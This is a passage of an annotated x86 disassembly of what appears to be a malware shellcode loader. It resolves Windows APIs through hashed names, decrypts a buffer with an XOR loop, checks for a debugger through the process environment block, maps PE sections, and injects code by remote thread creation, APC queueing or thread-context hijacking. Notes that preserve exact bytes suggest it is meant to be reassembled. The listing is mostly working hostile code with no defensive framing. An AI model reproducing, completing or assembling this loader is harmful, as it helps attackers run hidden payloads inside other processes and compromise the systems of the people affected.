00000675: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
00000678: 8b 47 10                   mov eax, dword ptr [edi + 0x10]
0000067b: 83 eb 01                   sub ebx, 1
0000067e: 83 c7 28                   add edi, 0x28
00000681: 89 44 24 08                mov dword ptr [esp + 8], eax
00000685: 8b 47 ec                   mov eax, dword ptr [edi - 0x14]
00000688: 01 e8                      add eax, ebp
0000068a: 89 44 24 04                mov dword ptr [esp + 4], eax
0000068e: 8b 44 24 48                mov eax, dword ptr [esp + 0x48]
00000692: 03 47 e4                   add eax, dword ptr [edi - 0x1c]
00000695: 89 04 24                   mov dword ptr [esp], eax
00000698: e8 f3 1c 00 00             call 0x2390
0000069d: 83 fb ff                   cmp ebx, -1
000006a0: 75 d6                      jne 0x678
000006a2: 8b 9c 24 80 00 00 00       mov ebx, dword ptr [esp + 0x80]
000006a9: 8b 7c 24 34                mov edi, dword ptr [esp + 0x34]
000006ad: 8d 44 24 48                lea eax, [esp + 0x48]
000006b1: 89 44 24 04                mov dword ptr [esp + 4], eax
000006b5: 89 3c 24                   mov dword ptr [esp], edi
000006b8: e8 d3 0d 00 00             call 0x1490
000006bd: 8b 4f 28                   mov ecx, dword ptr [edi + 0x28]
000006c0: 8b 44 24 48                mov eax, dword ptr [esp + 0x48]
000006c4: 01 c1                      add ecx, eax
000006c6: 03 40 3c                   add eax, dword ptr [eax + 0x3c]
000006c9: 0f b7 50 14                movzx edx, word ptr [eax + 0x14]
000006cd: 89 4c 24 38                mov dword ptr [esp + 0x38], ecx
000006d1: 0f b7 48 06                movzx ecx, word ptr [eax + 6]
000006d5: 8d 6c 10 18                lea ebp, [eax + edx + 0x18]
000006d9: 8b 83 14 01 00 00          mov eax, dword ptr [ebx + 0x114]
000006df: 89 4c 24 34                mov dword ptr [esp + 0x34], ecx
000006e3: 89 06                      mov dword ptr [esi], eax
000006e5: 8b 83 18 01 00 00          mov eax, dword ptr [ebx + 0x118]
000006eb: 89 46 04                   mov dword ptr [esi + 4], eax
000006ee: c7 44 24 04 08 00 00 00    mov dword ptr [esp + 4], 8
000006f6: 8b 83 24 01 00 00          mov eax, dword ptr [ebx + 0x124]
000006fc: 89 04 24                   mov dword ptr [esp], eax
000006ff: e8 0c 0f 00 00             call 0x1610
00000704: 8b 54 24 50                mov edx, dword ptr [esp + 0x50]
00000708: 8b 4c 24 34                mov ecx, dword ptr [esp + 0x34]
0000070c: 89 6e 18                   mov dword ptr [esi + 0x18], ebp
0000070f: 89 46 08                   mov dword ptr [esi + 8], eax
00000712: 8b 44 24 48                mov eax, dword ptr [esp + 0x48]
00000716: 89 56 14                   mov dword ptr [esi + 0x14], edx
00000719: 89 4e 1c                   mov dword ptr [esi + 0x1c], ecx
0000071c: 64 8b 15 30 00 00 00       mov edx, dword ptr fs:[0x30]
00000723: 8b 52 68                   mov edx, dword ptr [edx + 0x68]
00000726: 89 46 10                   mov dword ptr [esi + 0x10], eax
00000729: 83 e2 70                   and edx, 0x70
0000072c: 80 fa 70                   cmp dl, 0x70
0000072f: 0f 84 52 03 00 00          je 0xa87
00000735: 8d 79 ff                   lea edi, [ecx - 1]
00000738: 85 c9                      test ecx, ecx
0000073a: 75 4b                      jne 0x787
0000073c: e9 8f 00 00 00             jmp 0x7d0
00000741: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
00000748: 8b 44 24 5c                mov eax, dword ptr [esp + 0x5c]
0000074c: 89 44 24 10                mov dword ptr [esp + 0x10], eax
00000750: 8d 44 24 58                lea eax, [esp + 0x58]
00000754: 8d 4c 24 5c                lea ecx, [esp + 0x5c]
00000758: 83 ef 01                   sub edi, 1
0000075b: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
0000075f: 8d 44 24 54                lea eax, [esp + 0x54]
00000763: 83 c5 28                   add ebp, 0x28
00000766: 89 4c 24 14                mov dword ptr [esp + 0x14], ecx
0000076a: 89 44 24 08                mov dword ptr [esp + 8], eax
0000076e: c7 44 24 04 ff ff ff ff    mov dword ptr [esp + 4], 0xffffffff
00000776: 89 1c 24                   mov dword ptr [esp], ebx
00000779: e8 d2 21 00 00             call 0x2950
0000077e: 83 ff ff                   cmp edi, -1
00000781: 74 4d                      je 0x7d0
00000783: 8b 44 24 48                mov eax, dword ptr [esp + 0x48]
00000787: 03 45 0c                   add eax, dword ptr [ebp + 0xc]
0000078a: 89 44 24 54                mov dword ptr [esp + 0x54], eax
0000078e: 8b 45 08                   mov eax, dword ptr [ebp + 8]
00000791: c7 44 24 5c 00 00 00 00    mov dword ptr [esp + 0x5c], 0
00000799: 89 44 24 58                mov dword ptr [esp + 0x58], eax
0000079d: 8b 45 24                   mov eax, dword ptr [ebp + 0x24]
000007a0: a9 00 00 00 40             test eax, 0x40000000
000007a5: 74 0b                      je 0x7b2
000007a7: 99                         cdq
000007a8: 83 e2 02                   and edx, 2
000007ab: 83 c2 02                   add edx, 2
000007ae: 89 54 24 5c                mov dword ptr [esp + 0x5c], edx
000007b2: 25 00 00 00 60             and eax, 0x60000000
000007b7: 3d 00 00 00 60             cmp eax, 0x60000000
000007bc: 75 8a                      jne 0x748
000007be: c7 44 24 5c 20 00 00 00    mov dword ptr [esp + 0x5c], 0x20
000007c6: b8 20 00 00 00             mov eax, 0x20
000007cb: e9 7c ff ff ff             jmp 0x74c
000007d0: 8b 93 1c 01 00 00          mov edx, dword ptr [ebx + 0x11c]
000007d6: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
000007dc: 89 54 24 08                mov dword ptr [esp + 8], edx
000007e0: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
000007e8: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
000007eb: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
000007ee: 89 04 24                   mov dword ptr [esp], eax
000007f1: ff 53 64                   call dword ptr [ebx + 0x64]
000007f4: 83 ec 0c                   sub esp, 0xc
000007f7: e8 14 0a 00 00             call 0x1210
000007fc: 85 c0                      test eax, eax
000007fe: 0f 84 a4 02 00 00          je 0xaa8
00000804: c7 44 24 08 00 00 00 00    mov dword ptr [esp + 8], 0
0000080c: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00000814: c7 04 24 ff ff ff ff       mov dword ptr [esp], 0xffffffff
0000081b: ff 93 b0 00 00 00          call dword ptr [ebx + 0xb0]
00000821: 83 ec 0c                   sub esp, 0xc
00000824: 8b 46 28                   mov eax, dword ptr [esi + 0x28]
00000827: 85 c0                      test eax, eax
00000829: 0f 84 a9 00 00 00          je 0x8d8
0000082f: 8b 53 5c                   mov edx, dword ptr [ebx + 0x5c]
00000832: 85 d2                      test edx, edx
00000834: 0f 84 9e 00 00 00          je 0x8d8
0000083a: 8b 50 3c                   mov edx, dword ptr [eax + 0x3c]
0000083d: 8b 44 10 50                mov eax, dword ptr [eax + edx + 0x50]
00000841: 8b 56 34                   mov edx, dword ptr [esi + 0x34]
00000844: c7 04 24 00 00 00 00       mov dword ptr [esp], 0
0000084b: c1 ea 04                   shr edx, 4
0000084e: 05 ff 0f 00 00             add eax, 0xfff
00000853: 8d 3c d5 00 00 00 00       lea edi, [edx*8]
0000085a: 25 00 f0 ff ff             and eax, 0xfffff000
0000085f: 89 54 24 3c                mov dword ptr [esp + 0x3c], edx
00000863: 89 7c 24 04                mov dword ptr [esp + 4], edi
00000867: 89 44 24 34                mov dword ptr [esp + 0x34], eax
0000086b: e8 a0 0d 00 00             call 0x1610
00000870: 8b 54 24 3c                mov edx, dword ptr [esp + 0x3c]
00000874: 89 c5                      mov ebp, eax
00000876: 85 d2                      test edx, edx
00000878: 74 19                      je 0x893
0000087a: 8b 4e 38                   mov ecx, dword ptr [esi + 0x38]
0000087d: 01 c7                      add edi, eax
0000087f: 90                         nop
00000880: 89 08                      mov dword ptr [eax], ecx
00000882: 83 c0 08                   add eax, 8
00000885: 83 c1 10                   add ecx, 0x10
00000888: c7 40 fc 01 00 00 00       mov dword ptr [eax - 4], 1
0000088f: 39 c7                      cmp edi, eax
00000891: 75 ed                      jne 0x880
00000893: 8b 44 24 34                mov eax, dword ptr [esp + 0x34]
00000897: 89 54 24 0c                mov dword ptr [esp + 0xc], edx
0000089b: 89 6c 24 10                mov dword ptr [esp + 0x10], ebp
0000089f: 89 44 24 08                mov dword ptr [esp + 8], eax
000008a3: 8b 46 28                   mov eax, dword ptr [esi + 0x28]
000008a6: c7 04 24 ff ff ff ff       mov dword ptr [esp], 0xffffffff
000008ad: 89 44 24 04                mov dword ptr [esp + 4], eax
000008b1: ff 53 5c                   call dword ptr [ebx + 0x5c]
000008b4: 83 ec 14                   sub esp, 0x14
000008b7: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
000008bd: 89 6c 24 08                mov dword ptr [esp + 8], ebp
000008c1: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
000008c9: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
000008cc: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
000008cf: 89 04 24                   mov dword ptr [esp], eax
000008d2: ff 53 64                   call dword ptr [ebx + 0x64]
000008d5: 83 ec 0c                   sub esp, 0xc
000008d8: 8b 03                      mov eax, dword ptr [ebx]
000008da: c7 44 24 04 d8 8a 7f 7d    mov dword ptr [esp + 4], 0x7d7f8ad8   ; API hash 0x7d7f8ad8 -> RtlInitializeResource
000008e2: 89 1c 24                   mov dword ptr [esp], ebx
000008e5: 89 44 24 08                mov dword ptr [esp + 8], eax
000008e9: e8 b2 06 00 00             call 0xfa0
000008ee: 89 46 3c                   mov dword ptr [esi + 0x3c], eax
000008f1: 8b 84 24 84 00 00 00       mov eax, dword ptr [esp + 0x84]
000008f8: 83 78 14 02                cmp dword ptr [eax + 0x14], 2
000008fc: 0f 84 8e 01 00 00          je 0xa90
00000902: 8b 03                      mov eax, dword ptr [ebx]
00000904: c7 44 24 04 58 3f 1c d9    mov dword ptr [esp + 4], 0xd91c3f58   ; API hash 0xd91c3f58 -> NtCreateThreadEx
0000090c: 89 1c 24                   mov dword ptr [esp], ebx
0000090f: 89 44 24 08                mov dword ptr [esp + 8], eax
00000913: e8 88 06 00 00             call 0xfa0
00000918: 89 43 74                   mov dword ptr [ebx + 0x74], eax
0000091b: c7 44 24 08 01 00 00 00    mov dword ptr [esp + 8], 1
00000923: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
0000092b: 89 04 24                   mov dword ptr [esp], eax
0000092e: e8 ed 0b 00 00             call 0x1520
00000933: 66 89 43 78                mov word ptr [ebx + 0x78], ax
00000937: 8b 43 74                   mov eax, dword ptr [ebx + 0x74]
0000093a: 89 04 24                   mov dword ptr [esp], eax
0000093d: e8 8e 08 00 00             call 0x11d0
00000942: 89 43 7c                   mov dword ptr [ebx + 0x7c], eax
00000945: 8b 03                      mov eax, dword ptr [ebx]
00000947: c7 44 24 04 37 2c 70 5b    mov dword ptr [esp + 4], 0x5b702c37   ; API hash 0x5b702c37 -> NtAlertResumeThread; literal "7,p["
0000094f: 89 44 24 08                mov dword ptr [esp + 8], eax
00000953: 89 1c 24                   mov dword ptr [esp], ebx
00000956: e8 45 06 00 00             call 0xfa0
0000095b: 89 83 8c 00 00 00          mov dword ptr [ebx + 0x8c], eax
00000961: c7 44 24 08 01 00 00 00    mov dword ptr [esp + 8], 1
00000969: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00000971: 89 04 24                   mov dword ptr [esp], eax
00000974: e8 a7 0b 00 00             call 0x1520
00000979: 66 89 83 90 00 00 00       mov word ptr [ebx + 0x90], ax
00000980: 8b 83 8c 00 00 00          mov eax, dword ptr [ebx + 0x8c]
00000986: 89 04 24                   mov dword ptr [esp], eax
00000989: e8 42 08 00 00             call 0x11d0
0000098e: 89 83 94 00 00 00          mov dword ptr [ebx + 0x94], eax
00000994: 8b 84 24 84 00 00 00       mov eax, dword ptr [esp + 0x84]
0000099b: 8b 50 20                   mov edx, dword ptr [eax + 0x20]
0000099e: 85 d2                      test edx, edx
000009a0: 0f 84 da 01 00 00          je 0xb80
000009a6: 8b 84 24 84 00 00 00       mov eax, dword ptr [esp + 0x84]
000009ad: 8b 48 1c                   mov ecx, dword ptr [eax + 0x1c]
000009b0: 85 c9                      test ecx, ecx
000009b2: 74 2c                      je 0x9e0
000009b4: 8b bc 24 84 00 00 00       mov edi, dword ptr [esp + 0x84]
000009bb: 31 c0                      xor eax, eax
000009bd: eb 04                      jmp 0x9c3
000009bf: 90                         nop
000009c0: 8b 57 20                   mov edx, dword ptr [edi + 0x20]
000009c3: 30 0c 02                   xor byte ptr [edx + eax], cl
000009c6: 8b 4f 1c                   mov ecx, dword ptr [edi + 0x1c]
000009c9: 83 c0 01                   add eax, 1
000009cc: 39 c1                      cmp ecx, eax
000009ce: 77 f0                      ja 0x9c0
000009d0: 8b 84 24 84 00 00 00       mov eax, dword ptr [esp + 0x84]
000009d7: 8b 50 20                   mov edx, dword ptr [eax + 0x20]
000009da: 31 c0                      xor eax, eax
000009dc: 85 d2                      test edx, edx
000009de: 74 07                      je 0x9e7
000009e0: 89 d8                      mov eax, ebx
000009e2: e8 e9 02 00 00             call 0xcd0
000009e7: 8b 8c 24 84 00 00 00       mov ecx, dword ptr [esp + 0x84]
000009ee: 03 41 18                   add eax, dword ptr [ecx + 0x18]
000009f1: 89 46 3c                   mov dword ptr [esi + 0x3c], eax
000009f4: 89 44 24 14                mov dword ptr [esp + 0x14], eax
000009f8: 8d 44 24 5c                lea eax, [esp + 0x5c]
000009fc: c7 44 24 2c 00 00 00 00    mov dword ptr [esp + 0x2c], 0
00000a04: c7 44 24 28 00 00 02 00    mov dword ptr [esp + 0x28], 0x20000
00000a0c: c7 44 24 24 00 00 02 00    mov dword ptr [esp + 0x24], 0x20000
00000a14: c7 44 24 20 00 00 00 00    mov dword ptr [esp + 0x20], 0
00000a1c: c7 44 24 1c 01 00 00 00    mov dword ptr [esp + 0x1c], 1
00000a24: 89 74 24 18                mov dword ptr [esp + 0x18], esi
00000a28: c7 44 24 10 ff ff ff ff    mov dword ptr [esp + 0x10], 0xffffffff
00000a30: c7 44 24 0c 00 00 00 00    mov dword ptr [esp + 0xc], 0
00000a38: c7 44 24 08 ff 03 1f 00    mov dword ptr [esp + 8], 0x1f03ff
00000a40: 89 44 24 04                mov dword ptr [esp + 4], eax
00000a44: 89 1c 24                   mov dword ptr [esp], ebx
00000a47: c7 44 24 5c 00 00 00 00    mov dword ptr [esp + 0x5c], 0
00000a4f: e8 9c 1d 00 00             call 0x27f0
00000a54: 85 c0                      test eax, eax
00000a56: 75 2f                      jne 0xa87
00000a58: 8b 84 24 84 00 00 00       mov eax, dword ptr [esp + 0x84]
00000a5f: 8b 40 14                   mov eax, dword ptr [eax + 0x14]
00000a62: 85 c0                      test eax, eax
00000a64: 74 78                      je 0xade
00000a66: 83 f8 01                   cmp eax, 1
00000a69: 0f 84 19 01 00 00          je 0xb88
00000a6f: 8b 44 24 5c                mov eax, dword ptr [esp + 0x5c]
00000a73: c7 44 24 08 00 00 00 00    mov dword ptr [esp + 8], 0
00000a7b: 89 1c 24                   mov dword ptr [esp], ebx
00000a7e: 89 44 24 04                mov dword ptr [esp + 4], eax
00000a82: e8 49 1c 00 00             call 0x26d0
00000a87: 83 c4 6c                   add esp, 0x6c
00000a8a: 5b                         pop ebx
00000a8b: 5e                         pop esi
00000a8c: 5f                         pop edi
00000a8d: 5d                         pop ebp
00000a8e: c3                         ret
00000a8f: 90                         nop
00000a90: 89 34 24                   mov dword ptr [esp], esi
00000a93: 8b 44 24 38                mov eax, dword ptr [esp + 0x38]
00000a97: ff d0                      call eax
00000a99: 83 c4 6c                   add esp, 0x6c
00000a9c: 5b                         pop ebx
00000a9d: 5e                         pop esi
00000a9e: 5f                         pop edi
00000a9f: 5d                         pop ebp
00000aa0: c3                         ret
00000aa1: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
00000aa8: 8b 83 b8 00 00 00          mov eax, dword ptr [ebx + 0xb8]
00000aae: 89 44 24 10                mov dword ptr [esp + 0x10], eax
00000ab2: 0f b7 83 b4 00 00 00       movzx eax, word ptr [ebx + 0xb4]
00000ab9: c7 44 24 08 00 00 00 00    mov dword ptr [esp + 8], 0
00000ac1: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
00000ac5: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00000acd: c7 04 24 ff ff ff ff       mov dword ptr [esp], 0xffffffff
00000ad4: e8 54 f5 ff ff             call 0x2d
00000ad9: e9 46 fd ff ff             jmp 0x824
00000ade: 8b 43 04                   mov eax, dword ptr [ebx + 4]
00000ae1: c7 44 24 04 11 32 e6 ed    mov dword ptr [esp + 4], 0xede63211   ; API hash 0xede63211 -> QueueUserAPC
00000ae9: 89 1c 24                   mov dword ptr [esp], ebx
00000aec: 89 44 24 08                mov dword ptr [esp + 8], eax
00000af0: e8 ab 04 00 00             call 0xfa0
00000af5: 89 43 40                   mov dword ptr [ebx + 0x40], eax
00000af8: 8b 03                      mov eax, dword ptr [ebx]
00000afa: c7 44 24 04 ce 1d 0d c8    mov dword ptr [esp + 4], 0xc80d1dce   ; API hash 0xc80d1dce -> NtQueueApcThread
00000b02: 89 44 24 08                mov dword ptr [esp + 8], eax
00000b06: 89 1c 24                   mov dword ptr [esp], ebx
00000b09: e8 92 04 00 00             call 0xfa0
00000b0e: 89 83 80 00 00 00          mov dword ptr [ebx + 0x80], eax
00000b14: c7 44 24 08 01 00 00 00    mov dword ptr [esp + 8], 1
00000b1c: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00000b24: 89 04 24                   mov dword ptr [esp], eax
00000b27: e8 f4 09 00 00             call 0x1520
00000b2c: 66 89 83 84 00 00 00       mov word ptr [ebx + 0x84], ax
00000b33: 8b 83 80 00 00 00          mov eax, dword ptr [ebx + 0x80]
00000b39: 89 04 24                   mov dword ptr [esp], eax
00000b3c: e8 8f 06 00 00             call 0x11d0
00000b41: 89 83 88 00 00 00          mov dword ptr [ebx + 0x88], eax
00000b47: 8b 44 24 38                mov eax, dword ptr [esp + 0x38]
00000b4b: c7 44 24 14 00 00 00 00    mov dword ptr [esp + 0x14], 0
00000b53: 89 44 24 08                mov dword ptr [esp + 8], eax
00000b57: 8b 44 24 5c                mov eax, dword ptr [esp + 0x5c]
00000b5b: c7 44 24 10 00 00 00 00    mov dword ptr [esp + 0x10], 0
00000b63: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
00000b67: 89 44 24 04                mov dword ptr [esp + 4], eax
00000b6b: 89 1c 24                   mov dword ptr [esp], ebx
00000b6e: e8 7d 1e 00 00             call 0x29f0
00000b73: e9 f7 fe ff ff             jmp 0xa6f
00000b78: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
00000b7f: 90                         nop
00000b80: 8b 46 3c                   mov eax, dword ptr [esi + 0x3c]
00000b83: e9 6c fe ff ff             jmp 0x9f4
00000b88: 8b 03                      mov eax, dword ptr [ebx]
00000b8a: c7 44 24 04 9f e3 56 50    mov dword ptr [esp + 4], 0x5056e39f   ; API hash 0x5056e39f -> NtGetContextThread
00000b92: 89 1c 24                   mov dword ptr [esp], ebx
00000b95: 89 44 24 08                mov dword ptr [esp + 8], eax
00000b99: e8 02 04 00 00             call 0xfa0
00000b9e: 89 83 d4 00 00 00          mov dword ptr [ebx + 0xd4], eax
00000ba4: c7 44 24 08 01 00 00 00    mov dword ptr [esp + 8], 1
00000bac: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00000bb4: 89 04 24                   mov dword ptr [esp], eax
00000bb7: e8 64 09 00 00             call 0x1520
00000bbc: 66 89 83 d8 00 00 00       mov word ptr [ebx + 0xd8], ax
00000bc3: 8b 83 d4 00 00 00          mov eax, dword ptr [ebx + 0xd4]
00000bc9: 89 04 24                   mov dword ptr [esp], eax
00000bcc: e8 ff 05 00 00             call 0x11d0
00000bd1: 89 83 dc 00 00 00          mov dword ptr [ebx + 0xdc], eax
00000bd7: 8b 03                      mov eax, dword ptr [ebx]
00000bd9: c7 44 24 04 eb 95 f4 d3    mov dword ptr [esp + 4], 0xd3f495eb   ; API hash 0xd3f495eb -> NtSetContextThread
00000be1: 89 44 24 08                mov dword ptr [esp + 8], eax
00000be5: 89 1c 24                   mov dword ptr [esp], ebx
00000be8: e8 b3 03 00 00             call 0xfa0
00000bed: 89 83 e0 00 00 00          mov dword ptr [ebx + 0xe0], eax
00000bf3: c7 44 24 08 01 00 00 00    mov dword ptr [esp + 8], 1
00000bfb: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00000c03: 89 04 24                   mov dword ptr [esp], eax
00000c06: e8 15 09 00 00             call 0x1520
00000c0b: 66 89 83 e4 00 00 00       mov word ptr [ebx + 0xe4], ax
00000c12: 8b 83 e0 00 00 00          mov eax, dword ptr [ebx + 0xe0]
00000c18: 89 04 24                   mov dword ptr [esp], eax
00000c1b: e8 b0 05 00 00             call 0x11d0
00000c20: 89 83 e8 00 00 00          mov dword ptr [ebx + 0xe8], eax
00000c26: 8b 43 04                   mov eax, dword ptr [ebx + 4]
00000c29: c7 44 24 04 08 50 f8 5b    mov dword ptr [esp + 4], 0x5bf85008   ; API hash 0x5bf85008 -> GetThreadContext
00000c31: 89 44 24 08                mov dword ptr [esp + 8], eax
00000c35: 89 1c 24                   mov dword ptr [esp], ebx
00000c38: e8 63 03 00 00             call 0xfa0
00000c3d: 89 43 44                   mov dword ptr [ebx + 0x44], eax
00000c40: 8b 43 04                   mov eax, dword ptr [ebx + 4]
00000c43: c7 44 24 04 26 e6 8e 62    mov dword ptr [esp + 4], 0x628ee626   ; API hash 0x628ee626 -> SetThreadContext
00000c4b: 89 44 24 08                mov dword ptr [esp + 8], eax
00000c4f: 89 1c 24                   mov dword ptr [esp], ebx
00000c52: e8 49 03 00 00             call 0xfa0
00000c57: 89 43 48                   mov dword ptr [ebx + 0x48], eax
00000c5a: c7 44 24 04 cc 02 00 00    mov dword ptr [esp + 4], 0x2cc
00000c62: c7 04 24 00 00 00 00       mov dword ptr [esp], 0
00000c69: e8 a2 09 00 00             call 0x1610
00000c6e: c7 00 07 00 01 00          mov dword ptr [eax], 0x10007
00000c74: 89 c6                      mov esi, eax
00000c76: 89 44 24 08                mov dword ptr [esp + 8], eax
00000c7a: 8b 44 24 5c                mov eax, dword ptr [esp + 0x5c]
00000c7e: 89 1c 24                   mov dword ptr [esp], ebx
00000c81: 89 44 24 04                mov dword ptr [esp + 4], eax
00000c85: e8 56 1c 00 00             call 0x28e0
00000c8a: 8b 44 24 38                mov eax, dword ptr [esp + 0x38]
00000c8e: 89 86 b0 00 00 00          mov dword ptr [esi + 0xb0], eax
00000c94: 8b 44 24 5c                mov eax, dword ptr [esp + 0x5c]
00000c98: 89 74 24 08                mov dword ptr [esp + 8], esi
00000c9c: 89 44 24 04                mov dword ptr [esp + 4], eax
00000ca0: 89 1c 24                   mov dword ptr [esp], ebx
00000ca3: e8 e8 1d 00 00             call 0x2a90
00000ca8: e9 c2 fd ff ff             jmp 0xa6f
00000cad: 90                         nop
00000cae: 90                         nop
00000caf: 90                         nop
00000cb0: 8b 54 24 08                mov edx, dword ptr [esp + 8]
00000cb4: 8b 44 24 04                mov eax, dword ptr [esp + 4]
00000cb8: 85 d2                      test edx, edx
00000cba: 74 0c                      je 0xcc8
00000cbc: e9 0f 00 00 00             jmp 0xcd0   ; GAS-encoding override (exact bytes)
00000cc1: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
00000cc8: 31 c0                      xor eax, eax
00000cca: c3                         ret
00000ccb: 90                         nop
00000ccc: 90                         nop
00000ccd: 90                         nop
00000cce: 90                         nop
00000ccf: 90                         nop
00000cd0: 55                         push ebp
00000cd1: 57                         push edi
00000cd2: 89 c7                      mov edi, eax
00000cd4: b8 21 00 00 00             mov eax, 0x21
00000cd9: 56                         push esi
00000cda: 53                         push ebx
00000cdb: 89 d3                      mov ebx, edx
00000cdd: 83 ec 3c                   sub esp, 0x3c
00000ce0: 66 89 44 24 2e             mov word ptr [esp + 0x2e], ax
00000ce5: 8d 44 24 2e                lea eax, [esp + 0x2e]
00000ce9: 89 14 24                   mov dword ptr [esp], edx
00000cec: 89 44 24 04                mov dword ptr [esp + 4], eax
00000cf0: e8 5b 17 00 00             call 0x2450
00000cf5: 89 c5                      mov ebp, eax
00000cf7: 83 c0 01                   add eax, 1
00000cfa: 89 04 24                   mov dword ptr [esp], eax
00000cfd: 29 dd                      sub ebp, ebx
00000cff: e8 ac 08 00 00             call 0x15b0
00000d04: c7 04 24 00 00 00 00       mov dword ptr [esp], 0
00000d0b: 89 44 24 1c                mov dword ptr [esp + 0x1c], eax
00000d0f: 8d 45 01                   lea eax, [ebp + 1]
00000d12: 89 44 24 04                mov dword ptr [esp + 4], eax
00000d16: e8 f5 08 00 00             call 0x1610
00000d1b: 89 5c 24 04                mov dword ptr [esp + 4], ebx
00000d1f: 89 6c 24 08                mov dword ptr [esp + 8], ebp
00000d23: 89 c6                      mov esi, eax
00000d25: 89 04 24                   mov dword ptr [esp], eax
00000d28: e8 63 16 00 00             call 0x2390
00000d2d: c7 44 24 08 00 00 00 00    mov dword ptr [esp + 8], 0
00000d35: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00000d3d: 89 34 24                   mov dword ptr [esp], esi
00000d40: e8 6b 03 00 00             call 0x10b0
00000d45: 89 c3                      mov ebx, eax
00000d47: 85 c0                      test eax, eax
00000d49: 74 45                      je 0xd90
00000d4b: 8b 44 24 1c                mov eax, dword ptr [esp + 0x1c]
00000d4f: 89 5c 24 08                mov dword ptr [esp + 8], ebx
00000d53: 89 3c 24                   mov dword ptr [esp], edi
00000d56: 89 44 24 04                mov dword ptr [esp + 4], eax
00000d5a: e8 41 02 00 00             call 0xfa0
00000d5f: 89 c3                      mov ebx, eax
00000d61: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00000d67: 89 74 24 08                mov dword ptr [esp + 8], esi
00000d6b: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00000d73: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00000d76: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00000d79: 89 04 24                   mov dword ptr [esp], eax
00000d7c: ff 57 64                   call dword ptr [edi + 0x64]
00000d7f: 89 d8                      mov eax, ebx
00000d81: 83 ec 0c                   sub esp, 0xc
00000d84: 83 c4 3c                   add esp, 0x3c
00000d87: 5b                         pop ebx
00000d88: 5e                         pop esi
00000d89: 5f                         pop edi
00000d8a: 5d                         pop ebp
00000d8b: c3                         ret
00000d8c: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
00000d90: c7 44 24 08 00 00 00 00    mov dword ptr [esp + 8], 0
00000d98: 89 74 24 04                mov dword ptr [esp + 4], esi
00000d9c: 89 3c 24                   mov dword ptr [esp], edi
00000d9f: e8 bc 00 00 00             call 0xe60
00000da4: 89 c3                      mov ebx, eax
00000da6: 85 c0                      test eax, eax
00000da8: 74 b7                      je 0xd61
00000daa: eb 9f                      jmp 0xd4b
00000dac: 90                         nop
00000dad: 90                         nop
00000dae: 90                         nop
00000daf: 90                         nop
00000db0: 57                         push edi
00000db1: 56                         push esi
00000db2: 53                         push ebx
00000db3: 83 ec 30                   sub esp, 0x30
00000db6: 8b 5c 24 40                mov ebx, dword ptr [esp + 0x40]
00000dba: 8b 7c 24 44                mov edi, dword ptr [esp + 0x44]
00000dbe: 8b 74 24 48                mov esi, dword ptr [esp + 0x48]
00000dc2: 8b 43 04                   mov eax, dword ptr [ebx + 4]
00000dc5: 89 1c 24                   mov dword ptr [esp], ebx
00000dc8: c7 44 24 04 e4 a9 d8 26    mov dword ptr [esp + 4], 0x26d8a9e4   ; API hash 0x26d8a9e4 -> GetSystemTimeAsFileTime
00000dd0: 89 44 24 08                mov dword ptr [esp + 8], eax
00000dd4: e8 c7 01 00 00             call 0xfa0
00000dd9: 8d 54 24 28                lea edx, [esp + 0x28]
00000ddd: 89 43 4c                   mov dword ptr [ebx + 0x4c], eax
00000de0: 89 14 24                   mov dword ptr [esp], edx
00000de3: ff d0                      call eax
00000de5: 83 ec 04                   sub esp, 4
00000de8: 8b 44 24 2c                mov eax, dword ptr [esp + 0x2c]
00000dec: c7 44 24 08 80 96 98 00    mov dword ptr [esp + 8], 0x989680
00000df4: c7 44 24 0c 00 00 00 00    mov dword ptr [esp + 0xc], 0
00000dfc: 89 c2                      mov edx, eax
00000dfe: 31 c0                      xor eax, eax
00000e00: 89 44 24 18                mov dword ptr [esp + 0x18], eax
00000e04: 8b 44 24 28                mov eax, dword ptr [esp + 0x28]
00000e08: 89 54 24 1c                mov dword ptr [esp + 0x1c], edx
00000e0c: 31 d2                      xor edx, edx
00000e0e: 03 44 24 18                add eax, dword ptr [esp + 0x18]
00000e12: 13 54 24 1c                adc edx, dword ptr [esp + 0x1c]
00000e16: 05 00 80 c1 2a             add eax, 0x2ac18000
00000e1b: 81 d2 21 4e 62 fe          adc edx, 0xfe624e21
00000e21: 89 04 24                   mov dword ptr [esp], eax
00000e24: 89 54 24 04                mov dword ptr [esp + 4], edx
00000e28: e8 63 f4 ff ff             call 0x290
00000e2d: 39 f8                      cmp eax, edi
00000e2f: b8 00 00 00 00             mov eax, 0
00000e34: 19 f2                      sbb edx, esi
00000e36: 0f 4d f8                   cmovge edi, eax
00000e39: 0f 4d f0                   cmovge esi, eax
00000e3c: 89 bb 08 01 00 00          mov dword ptr [ebx + 0x108], edi
